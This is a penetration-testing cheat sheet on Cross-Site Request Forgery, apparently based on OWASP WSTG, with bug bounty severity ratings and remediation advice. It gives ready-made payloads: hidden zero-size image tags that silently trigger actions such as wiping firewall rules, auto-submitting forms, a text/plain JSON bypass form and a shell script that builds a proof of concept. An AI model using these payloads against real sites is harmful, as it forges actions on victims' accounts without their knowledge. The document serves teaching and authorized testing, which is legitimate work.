## 🎯 What This Test Is For

CSRF tricks a LOGGED-IN victim's browser into firing a request they never intended — because the browser automatically attaches session cookies/auth info to every request, regardless of what page triggered it. The attacker never sees the victim's session — they just get the victim's OWN browser to act on their behalf.

> 🔥 If the target is an admin account, a single crafted link/image can compromise the entire application — no credentials stolen, just a forged request riding on a valid session.

---

## 🧩 What CSRF Actually Relies On

```
1️⃣ Browser auto-attaches session info (cookies / HTTP auth) to every request
2️⃣ Attacker knows a valid app URL/request/functionality to target
3️⃣ App identifies the user PURELY from browser-supplied info (cookie/HTTP auth)
   → NOT vulnerable if session also requires something the browser
     won't automatically send (e.g. a CSRF token)
4️⃣ (Optional, but makes exploitation easier) HTML tags that auto-fire
   requests, like <img src="...">
```

## Points 1-3 are what make the vulnerability EXIST. Point 4 just makes it easier to WEAPONIZE (no click needed).

## 🕵️ The Core Exploit Pattern

```
1. Victim logs into site.com — browser now holds a session cookie
2. Attacker crafts a link/page that sends a request to site.com
   (email, malicious site, third-party HTML — anywhere)
3. Victim's browser visits/loads that content
4. Browser AUTOMATICALLY attaches the site.com session cookie to the request
5. site.com sees a "valid" authenticated request → executes it
   (victim never intended this action)
```

The request can be delivered via:

```
- A link the victim clicks
- Typing/pasting a URL (less realistic for attack, but same mechanism)
- An embedded <img> tag that fires automatically, no click required
```

---

## 🖼️ The Classic Silent Trigger — `<img>` Tag Trick

```html
<img src="https://www.company.example/action" width="0" height="0">
```

```
- Browser tries to "load an image" from that URL
- Doesn't matter that it's not really an image — the GET request fires anyway
- 0x0 size = completely invisible to the victim
- Works even just from VIEWING an email in an integrated mail client
```

> This means the victim doesn't even need to click anything — just opening a malicious email or webpage is enough.

---

## 🔥 Real-World Style Example — Firewall Rule Deletion

```
Delete one rule:
https://[target]/fwmgt/delete?rule=1

Delete ALL rules:
https://[target]/fwmgt/delete?rule=*
```

If the victim (an authenticated firewall admin) is lured into loading a page containing:

```html
<img src="https://target/fwmgt/delete?rule=*" width="0" height="0">
```

Their browser fires the request WITH their valid session cookie → **entire firewall ruleset wiped**, victim had no idea it happened.

> 🔑 Note: this even works against INTERNAL/intranet-only apps — the attacker doesn't need direct access to the target, they just need the VICTIM's browser to be able to reach it.

---

## 🕵️ How to Test

### Step 1 — Check How Session Is Identified

```
Is the session identified PURELY by:
- Cookies?
- HTTP Basic/Digest authentication? (NOT form-based auth — that's different)

→ If YES to either, and there's no additional per-request secret
  (like a CSRF token), the app is likely vulnerable.
```

### Step 2 — Test GET-based Actions

```
1. Perform an authenticated action normally, note the exact GET URL
2. Log out (or open a separate/incognito context, still logged in
   originally)
3. Build a page with that URL embedded as a link or <img> tag
4. Load that page while authenticated
5. Did the action execute without any prompt/confirmation/token check?
```

### Step 3 — Test POST-based Actions (auto-submitting form)

```html
<html>
<body onload='document.CSRF.submit()'>
<form action='http://targetWebsite/Authenticate.jsp' method='POST' name='CSRF'>
<input type='hidden' name='name' value='Hacked'>
<input type='hidden' name='password' value='Hacked'>
</form>
</body>
</html>
```

```
1. Host this HTML on any external/test server
2. Visit it while authenticated to the target app in the same browser
3. Does the form auto-submit and successfully perform the action?
```

> ⚠️ Common misconception: "we use POST, so we're safe from CSRF." **False.** JavaScript can auto-submit a form on page load — POST alone does NOT prevent CSRF.

### Step 4 — Test JSON-based Endpoints

JSON APIs seem safer since they don't use standard query params — but can still be bypassed using `enctype='text/plain'`:

```html
<html>
<body>
<script>history.pushState('', '', '/')</script>
<form action='http://victimsite.com' method='POST' enctype='text/plain'>
<input type='hidden'
  name='{"name":"hacked","password":"hacked","padding":"'
  value='something"}' />
<input type='submit' value='Submit request' />
</form>
</body>
</html>
```

This crafts a raw POST body that LOOKS like valid JSON to the server:

```
POST / HTTP/1.1
Host: victimsite.com
Content-Type: text/plain

{"name":"hacked","password":"hacked","padding":"=something"}
```

> The server often accepts this "loosely typed" JSON body without validating `Content-Type: application/json` strictly, ignoring the harmless `padding` field, and processing the malicious `name`/`password` fields normally.

```
Test: try this "raw JSON via text/plain form" trick against JSON API
endpoints — does the server accept it despite the wrong Content-Type?
```

---

## 🛠️ Full Test Checklist

```bash
# 1. Identify how session is tracked (cookie? HTTP auth? form auth+cookie?)
curl -I https://target.com/dashboard

# 2. Note a sensitive GET-based action's exact URL
# e.g. https://target.com/account/delete?id=5

# 3. Build a minimal PoC page
cat > csrf_poc.html << 'EOF'
<html><body onload='document.CSRF.submit()'>
<form action='https://target.com/account/delete' method='POST' name='CSRF'>
<input type='hidden' name='id' value='5'>
</form>
</body></html>
EOF

# 4. Open csrf_poc.html in a browser WHILE logged into target.com
# → does the action execute without any extra confirmation/token?

# 5. Check response/request for CSRF token presence
curl -s https://target.com/account/settings | grep -i "csrf\|token\|nonce"

# 6. If a token IS present, test if it's actually validated:
#    - remove it entirely from the request
#    - reuse an OLD/expired token
#    - use ANOTHER user's valid token
#    → does the request still succeed in any of these cases?

# 7. Test JSON endpoints with the enctype='text/plain' bypass technique
```

---

## 💡 Bug Bounty Relevance

| Finding                                                                            | Severity         |
| ---------------------------------------------------------------------------------- | ---------------- |
| CSRF on account takeover-relevant action (change email/password)                   | 🔴 Critical      |
| CSRF on admin-level destructive action (delete data, modify config)                | 🔴 Critical      |
| CSRF on state-changing action with real business impact (funds transfer, purchase) | 🔴 Critical      |
| CSRF token present but not actually validated server-side                          | 🔴 Critical      |
| CSRF on low-impact action (e.g. changing a UI preference)                          | 🟡 Low-Medium    |
| Proper CSRF token validated + SameSite cookie protection in place                  | ✅ Not vulnerable |

---

## ⚡ Quick Wins — Always Try First

```
- Build a simple auto-submitting HTML form for any state-changing POST
- Try the exact GET-based action URL in an <img src=""> tag
- Check if a CSRF token exists — then try removing it or reusing an old one
- Test JSON endpoints with enctype='text/plain' bypass
- Check SameSite cookie attribute — Strict/Lax provides partial CSRF defense
```

---

## 🔧 Remediation

- Implement anti-CSRF tokens: unique, unpredictable, tied to the user's session, validated server-side on EVERY state-changing request
- Never rely on POST alone as a CSRF defense — it doesn't stop auto-submitting forms
- Set `SameSite=Strict` or `Lax` on session cookies as defense-in-depth (not a full replacement for tokens)
- Validate `Content-Type` strictly on JSON APIs to prevent the `text/plain` bypass trick
- Re-authenticate (password confirmation) for highly sensitive actions (password change, funds transfer, etc.)
- See the OWASP CSRF Prevention Cheat Sheet for full guidance

---

_Source: OWASP WSTG v4.2 — WSTG-SESS-05_